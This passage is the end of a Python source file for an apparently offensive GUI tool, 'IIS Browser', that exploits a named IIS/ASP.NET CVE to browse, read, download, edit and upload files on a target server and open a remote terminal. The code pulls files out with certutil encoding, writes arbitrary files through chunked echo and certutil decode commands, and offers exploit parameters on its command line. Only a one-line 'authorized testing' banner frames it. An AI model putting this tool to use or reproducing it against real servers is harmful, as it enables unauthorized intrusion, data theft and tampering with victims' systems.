                  bg='#3c3f41', fg='#ddd', relief='flat',
                  padx=8).pack(side='right', padx=2, pady=2)
        tk.Button(tb, text='Download',
                  command=lambda: self._download(path),
                  bg='#3c3f41', fg='#ddd', relief='flat',
                  padx=8).pack(side='right', padx=2, pady=2)
        tk.Button(tb, text='Close', command=win.destroy,
                  bg='#3c3f41', fg='#ddd', relief='flat',
                  padx=8).pack(side='right', padx=2, pady=2)

        frame = tk.Frame(win, bg='#1e1e1e')
        frame.pack(fill='both', expand=True)
        text = tk.Text(frame, wrap='none', font=('Courier', 10),
                       bg='#1e1e1e', fg='#d4d4d4', insertbackground='white')
        vsb = tk.Scrollbar(frame, orient='vertical', command=text.yview)
        hsb = tk.Scrollbar(frame, orient='horizontal', command=text.xview)
        text.config(yscrollcommand=vsb.set, xscrollcommand=hsb.set)
        vsb.pack(side='right', fill='y')
        hsb.pack(side='bottom', fill='x')
        text.pack(side='left', fill='both', expand=True)
        text.insert('1.0', content)
        text.config(state='disabled')
        tk.Label(win, text=f'{len(content)} bytes', anchor='w',
                 bg='#007acc', fg='white', padx=8).pack(fill='x')

    def _preview_image(self, path: str) -> None:
        tmp = f'%TEMP%\\img_{uuid.uuid4().hex[:8]}.b64'
        cmd = (f'certutil -encode "{path}" "{tmp}" && '
               f'type "{tmp}" && del "{tmp}"')
        self._run(cmd, lambda ok, out, err, s:
                  self._show_image(ok, out, err, s, path))

    def _show_image(self, ok: bool, out: str, err: str, status: str,
                    path: str) -> None:
        self.status_var.set('Ready')
        if not ok:
            self._preview_binary(path)
            return
        lines = []
        cap = False
        for line in out.splitlines():
            if '-----BEGIN CERTIFICATE-----' in line:
                cap = True
                continue
            if '-----END CERTIFICATE-----' in line:
                cap = False
                continue
            if cap:
                lines.append(line.strip())
        if not lines:
            self._preview_binary(path)
            return
        try:
            data = base64.b64decode(''.join(lines))
        except Exception:
            self._preview_binary(path)
            return

        win = tk.Toplevel(self)
        win.title(path)
        win.geometry('800x600')
        win.configure(bg='#1e1e1e')
        try:
            from io import BytesIO
            img = Image.open(BytesIO(data))
            img.thumbnail((780, 540))
            photo = ImageTk.PhotoImage(img)
            tk.Label(win, image=photo, bg='#1e1e1e').pack(
                expand=True, fill='both', padx=10, pady=10)
            win._photo = photo
            tk.Label(win,
                     text=f'{img.size[0]}x{img.size[1]} ({len(data)} bytes)',
                     bg='#007acc', fg='white', padx=8).pack(
                         fill='x', side='bottom')
        except Exception as e:
            tk.Label(win,
                     text=f'Cannot show image: {e}\n'
                          f'({len(data)} bytes downloaded)',
                     bg='#1e1e1e', fg='#ddd').pack(expand=True)

    def _preview_pdf_info(self, path: str) -> None:
        win = tk.Toplevel(self)
        win.title(path)
        win.geometry('500x300')
        win.configure(bg='#1e1e1e')
        tk.Label(win, text='📄 PDF File', bg='#1e1e1e', fg='#ddd',
                 font=('Segoe UI', 14)).pack(pady=20)
        tk.Label(win, text=path, bg='#1e1e1e', fg='#aaa',
                 wraplength=480).pack(pady=5)
        tk.Label(win, text='Cannot preview PDF in-app.\n'
                           'Download to view locally.',
                 bg='#1e1e1e', fg='#ffcc00').pack(pady=15)
        tk.Button(win, text='Download',
                  command=lambda: (win.destroy(), self._download(path)),
                  bg='#3c3f41', fg='#ddd', padx=12, pady=6).pack(pady=5)
        tk.Button(win, text='Close', command=win.destroy,
                  bg='#3c3f41', fg='#ddd', padx=12, pady=6).pack()

    def _preview_binary(self, path: str) -> None:
        tmp = f'%TEMP%\\hex_{uuid.uuid4().hex[:8]}.b64'
        cmd = (f'certutil -encode "{path}" "{tmp}" && '
               f'type "{tmp}" && del "{tmp}"')
        self._run(cmd, lambda ok, out, err, s:
                  self._show_binary(ok, out, err, s, path))

    def _show_binary(self, ok: bool, out: str, err: str, status: str,
                     path: str) -> None:
        self.status_var.set('Ready')
        if not ok:
            messagebox.showerror('Error', f'Cannot read binary: {status}')
            return
        lines = []
        cap = False
        for line in out.splitlines():
            if '-----BEGIN CERTIFICATE-----' in line:
                cap = True
                continue
            if '-----END CERTIFICATE-----' in line:
                cap = False
                continue
            if cap:
                lines.append(line.strip())
        if not lines:
            messagebox.showerror('Error', 'No data')
            return
        try:
            data = base64.b64decode(''.join(lines))
        except Exception as e:
            messagebox.showerror('Error', f'Decode failed: {e}')
            return
        content = f'File: {path}\nSize: {len(data)} bytes\n\n'
        content += hexdump(data)
        self._make_text_window(path + ' (hex)', content)

    def _edit_file(self, path: str) -> None:
        self.status_var.set(f'Loading for edit: {path} ...')
        self._run(f'type "{path}"',
                  lambda ok, out, err, s:
                  self._show_edit_dialog(ok, out, err, s, path))

    def _show_edit_dialog(self, ok: bool, out: str, err: str, status: str,
                          path: str) -> None:
        self.status_var.set('Ready')
        if not ok:
            messagebox.showerror('Edit',
                                 f'Cannot read file for editing:\n{status}')
            return

        if '\x00' in out or (len(out) > 0 and
                             sum(1 for c in out[:1000]
                                 if ord(c) < 32 and c not in '\r\n\t') > 50):
            if not messagebox.askyesno(
                    'Edit',
                    'File appears to be binary. Editing may corrupt it.\n'
                    'Continue anyway?'):
                return

        win = tk.Toplevel(self)
        win.title(f'Edit: {path}')
        win.geometry('900x650')
        win.configure(bg='#1e1e1e')

        tb = tk.Frame(win, bg='#2b2b2b')
        tb.pack(fill='x')
        tk.Label(tb, text=path, anchor='w', bg='#2b2b2b', fg='#ddd',
                 font=('Courier', 9)).pack(side='left', fill='x',
                                            expand=True, padx=8, pady=4)

        frame = tk.Frame(win, bg='#1e1e1e')
        frame.pack(fill='both', expand=True)
        text = tk.Text(frame, wrap='none', font=('Courier', 10),
                       bg='#1e1e1e', fg='#d4d4d4', insertbackground='white')
        vsb = tk.Scrollbar(frame, orient='vertical', command=text.yview)
        hsb = tk.Scrollbar(frame, orient='horizontal', command=text.xview)
        text.config(yscrollcommand=vsb.set, xscrollcommand=hsb.set)
        vsb.pack(side='right', fill='y')
        hsb.pack(side='bottom', fill='x')
        text.pack(side='left', fill='both', expand=True)
        text.insert('1.0', out)

        def save_and_close():
            new_content = text.get('1.0', 'end-1c')
            win.destroy()
            self._upload_content(path, new_content)

        tk.Button(tb, text='💾 Save', command=save_and_close,
                  bg='#2d7d2d', fg='white', relief='flat',
                  padx=12, pady=4).pack(side='right', padx=4, pady=2)
        tk.Button(tb, text='Cancel', command=win.destroy,
                  bg='#3c3f41', fg='#ddd', relief='flat',
                  padx=12, pady=4).pack(side='right', padx=2, pady=2)

    def _upload_content(self, path: str, content: str) -> None:
        data = content.encode('utf-8')
        b64 = base64.b64encode(data).decode()
        self.status_var.set(f'Saving {path} ({len(data)} bytes) ...')
        tmp = f'%TEMP%\\sv_{uuid.uuid4().hex[:8]}.b64'

        def step_chunk_start(ok, out, err, s):
            if not ok:
                self.status_var.set(f'Save failed: {s}')
                return
            step_chunk(0)

        def step_chunk(idx):
            if idx >= len(b64):
                step_decode()
                return
            chunk = b64[idx:idx + 500]

            def on_chunk(ok, out, err, s, ni=idx + 500):
                if ok:
                    step_chunk(ni)
                else:
                    self._run(f'del "{tmp}" 2>nul', lambda *a: None)
                    self.status_var.set(f'Chunk failed: {s}')

            self._run(f'echo {chunk}>> "{tmp}"', on_chunk)

        def step_decode():
            cmd = f'certutil -decode "{tmp}" "{path}" && del "{tmp}"'

            def on_done(ok, out, err, s):
                self.status_var.set(
                    f'Saved {path}' if ok else f'Decode failed: {s}')
                if ok:
                    self.refresh()

            self._run(cmd, on_done)

        self._run(f'type nul > "{tmp}"', step_chunk_start)

    def _upload_dialog(self) -> None:
        local = filedialog.askopenfilename(title='Select file to upload')
        if not local:
            return
        try:
            with open(local, 'rb') as f:
                data = f.read()
        except OSError as e:
            messagebox.showerror('Upload', f'Cannot read local file:\n{e}')
            return
        name = os.path.basename(local)
        remote = self.current_path.rstrip('\\') + '\\' + name
        b64 = base64.b64encode(data).decode()
        tmp = f'%TEMP%\\up_{uuid.uuid4().hex[:8]}.b64'
        self.status_var.set(
            f'Uploading {name} ({len(data)} bytes) -> {remote} ...')

        def step_chunk_start(ok, out, err, s):
            if not ok:
                self.status_var.set(f'Upload init failed: {s}')
                return
            step_chunk(0)

        def step_chunk(idx):
            if idx >= len(b64):
                step_decode()
                return
            chunk = b64[idx:idx + 500]

            def on_chunk(ok, out, err, s, ni=idx + 500):
                if ok:
                    step_chunk(ni)
                else:
                    self._run(f'del "{tmp}" 2>nul', lambda *a: None)
                    self.status_var.set(f'Chunk failed: {s}')

            self._run(f'echo {chunk}>> "{tmp}"', on_chunk)

        def step_decode():
            cmd = f'certutil -decode "{tmp}" "{remote}" && del "{tmp}"'

            def on_done(ok, out, err, s):
                self.status_var.set(
                    f'Uploaded {name} ({len(data)} bytes)'
                    if ok else f'Decode failed: {s}')
                if ok:
                    self.refresh()

            self._run(cmd, on_done)

        self._run(f'type nul > "{tmp}"', step_chunk_start)

    def _download(self, path: str) -> None:
        tmp = f'%TEMP%\\dl_{uuid.uuid4().hex[:8]}.b64'
        self.status_var.set(f'Downloading {path} ...')
        cmd = (f'certutil -encode "{path}" "{tmp}" && '
               f'type "{tmp}" && del "{tmp}"')
        self._run(cmd, lambda ok, out, err, s:
                  self._on_download(ok, out, err, s, path))

    def _on_download(self, ok: bool, out: str, err: str, status: str,
                     path: str) -> None:
        self.status_var.set('Ready')
        if not ok:
            messagebox.showerror('Error', f'Download failed: {status}')
            return
        lines = []
        cap = False
        for line in out.splitlines():
            if '-----BEGIN CERTIFICATE-----' in line:
                cap = True
                continue
            if '-----END CERTIFICATE-----' in line:
                cap = False
                continue
            if cap:
                lines.append(line.strip())
        if not lines:
            messagebox.showerror('Error', 'No base64 in output')
            return
        try:
            data = base64.b64decode(''.join(lines))
        except Exception as e:
            messagebox.showerror('Error', f'Decode failed: {e}')
            return
        default_name = path.replace('\\', '/').rsplit('/', 1)[-1]
        target = filedialog.asksaveasfilename(
            initialfile=default_name, title='Save as')
        if not target:
            return
        try:
            with open(target, 'wb') as f:
                f.write(data)
            messagebox.showinfo('Saved',
                                f'{len(data)} bytes saved to:\n{target}')
            self.status_var.set(f'Saved: {target}')
        except Exception as e:
            messagebox.showerror('Error', f'Cannot save: {e}')


class FileBrowser:
    """Main browser window with tabs and terminal."""

    def __init__(self, backend: Backend, landing: str, start_path: str):
        self.backend = backend
        self.landing = landing
        self.start_path = start_path
        self.tabs: List[FileTreeView] = []
        self.root = tk.Tk()
        self.root.title("IIS Browser — " + backend.args.target)
        self.root.geometry("1500x800")
        self.root.configure(bg='#1e1e1e')
        self._build_ui()
        self._bind_shortcuts()
        self._new_tab(self.start_path)

    def _build_ui(self) -> None:
        paned = tk.PanedWindow(
            self.root, orient='horizontal', bg='#1a1a1a',
            sashwidth=6, sashrelief='raised', showhandle=False, bd=0)
        paned.pack(fill='both', expand=True)

        left = tk.Frame(paned, bg='#1e1e1e')
        paned.add(left, minsize=500, width=900)

        tab_bar = tk.Frame(left, bg='#2b2b2b')
        tab_bar.pack(fill='x', side='top')
        tk.Button(tab_bar, text='+ New tab',
                  command=lambda: self._new_tab(self.start_path),
                  bg='#3c3f41', fg='#ddd', relief='flat',
                  padx=8, pady=3).pack(side='left', padx=4, pady=2)
        tk.Button(tab_bar, text='✕ Close tab',
                  command=self._close_tab,
                  bg='#3c3f41', fg='#ddd', relief='flat',
                  padx=8, pady=3).pack(side='left', padx=4, pady=2)

        self.notebook = ttk.Notebook(left)
        self.notebook.pack(fill='both', expand=True)

        self.terminal = TerminalPanel(
            paned, self.backend, self.landing,
            initial_cwd=self.start_path)
        paned.add(self.terminal.frame, minsize=350, width=550)

    def _bind_shortcuts(self) -> None:
        r = self.root
        r.bind('<F5>', lambda e: self._active_tab().refresh()
               if self._active_tab() else None)
        r.bind('<Control-f>', self._shortcut_search)
        r.bind('<Control-l>', lambda e: self.terminal._clear())
        r.bind('<Control-t>', lambda e: self._new_tab(self.start_path))
        r.bind('<Control-w>', lambda e: self._close_tab())
        r.bind('<Alt-Left>',
               lambda e: self._active_tab().go_back()
               if self._active_tab() else None)
        r.bind('<Alt-Right>',
               lambda e: self._active_tab().go_forward()
               if self._active_tab() else None)
        r.bind('<Alt-Up>',
               lambda e: self._active_tab().go_up()
               if self._active_tab() else None)

    def _shortcut_search(self, event) -> None:
        tab = self._active_tab()
        if tab:
            tab.search_entry.focus_set()
            tab.search_entry.select_range(0, 'end')

    def _active_tab(self) -> Optional[FileTreeView]:
        try:
            idx = self.notebook.index(self.notebook.select())
            return self.tabs[idx]
        except Exception:
            return None

    def _new_tab(self, path: str) -> None:
        tab = FileTreeView(
            self.notebook, self.backend, self.landing, path,
            on_path_change=lambda p: self.terminal.set_cwd(p))
        name = path.split('\\')[-1] or path
        self.notebook.add(tab, text=f'📁 {name}')
        self.tabs.append(tab)
        self.notebook.select(len(self.tabs) - 1)

    def _close_tab(self) -> None:
        if len(self.tabs) <= 1:
            messagebox.showinfo('Close tab', 'Cannot close the last tab')
            return
        idx = self.notebook.index(self.notebook.select())
        self.notebook.forget(idx)
        self.tabs.pop(idx)

    def run(self) -> None:
        self.root.after(200, self.terminal.focus)
        self.root.after(400, self.terminal.focus)
        self.root.mainloop()


def build_parser() -> argparse.ArgumentParser:
    p = argparse.ArgumentParser(
        prog="iisbrowser.py",
        description="IIS Browser — GUI file browser + terminal "
                    "(authorized testing only)")
    p.add_argument("--target", required=True)
    p.add_argument("--technique",
                   choices=("universal", "page", "page-cookieless"),
                   default="universal")
    p.add_argument("--page")
    p.add_argument("--page-path")
    p.add_argument("--winsxs", action="append", metavar="DIR")
    p.add_argument("--winsxs-file", metavar="PATH")
    p.add_argument("--base-path", default="/")
    p.add_argument("--nonce")
    p.add_argument("--max-segment", type=int, default=Config.URI_SEG_LIMIT)
    p.add_argument("--dots", type=int, default=Config.DOT_COUNT)
    p.add_argument("--timeout", type=float, default=Config.DEFAULT_TIMEOUT)
    p.add_argument("--verify-tls", action="store_true")
    p.add_argument("--insecure", action="store_true")
    p.add_argument("--proxy")
    p.add_argument("--verbose", action="store_true")
    p.add_argument("--stop-on-first", action="store_true")
    p.add_argument("--read-retries", type=int, default=3)
    p.add_argument("--read-delay", type=float, default=0.5)
    p.add_argument("--start-path", default=None)
    return p


def main(argv: Optional[List[str]] = None) -> int:
    args = build_parser().parse_args(argv)
    args.dry_run = False

    print("=" * 62)
    print("  IIS Browser — File Browser + Terminal")
    print("  CVE-2026-142748 (IIS + ASP.NET Framework)")
    print("=" * 62)
    print("[!] Only for security testing with WRITTEN authorization.")
    print()

    backend = Backend(args)
    targets = backend.targets()
    Output.info(f"target    : {args.target}")
    Output.info(f"technique : {args.technique}")

    landing = CommandHandlers._probe_landing(args, backend.runner, targets)
    if landing is None:
        Output.fail("No usable landing point found")
        return 1
    Output.ok(f"landing   : {landing or '/'}")

    if args.start_path:
        start = args.start_path
    else:
        Output.info("Auto-detecting start path ...")
        start = detect_start_path(backend, landing)
        Output.ok(f"start     : {start}")

    Output.info("Opening GUI ...")
    browser = FileBrowser(backend, landing, start)
    browser.run()
    return 0


if __name__ == "__main__":
    sys.exit(main())